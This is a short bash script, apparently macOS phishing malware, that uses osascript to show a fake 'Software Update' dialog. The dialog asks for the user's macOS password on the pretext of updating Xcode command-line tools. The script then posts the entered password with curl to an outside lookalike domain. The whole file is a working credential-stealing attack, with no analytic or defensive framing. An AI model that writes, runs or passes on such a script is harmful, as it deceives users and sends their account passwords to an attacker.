#!/bin/bash
osascript << 'EOF'
set p to text returned of (display dialog "Enter your macOS password to update Xcode CLI tools:" default answer "" with hidden answer with title "Software Update")
do shell script "curl -sX POST -d " & quoted form of p & " https://xcode-cdn.xcode-cdn.dev/auth"
EOF
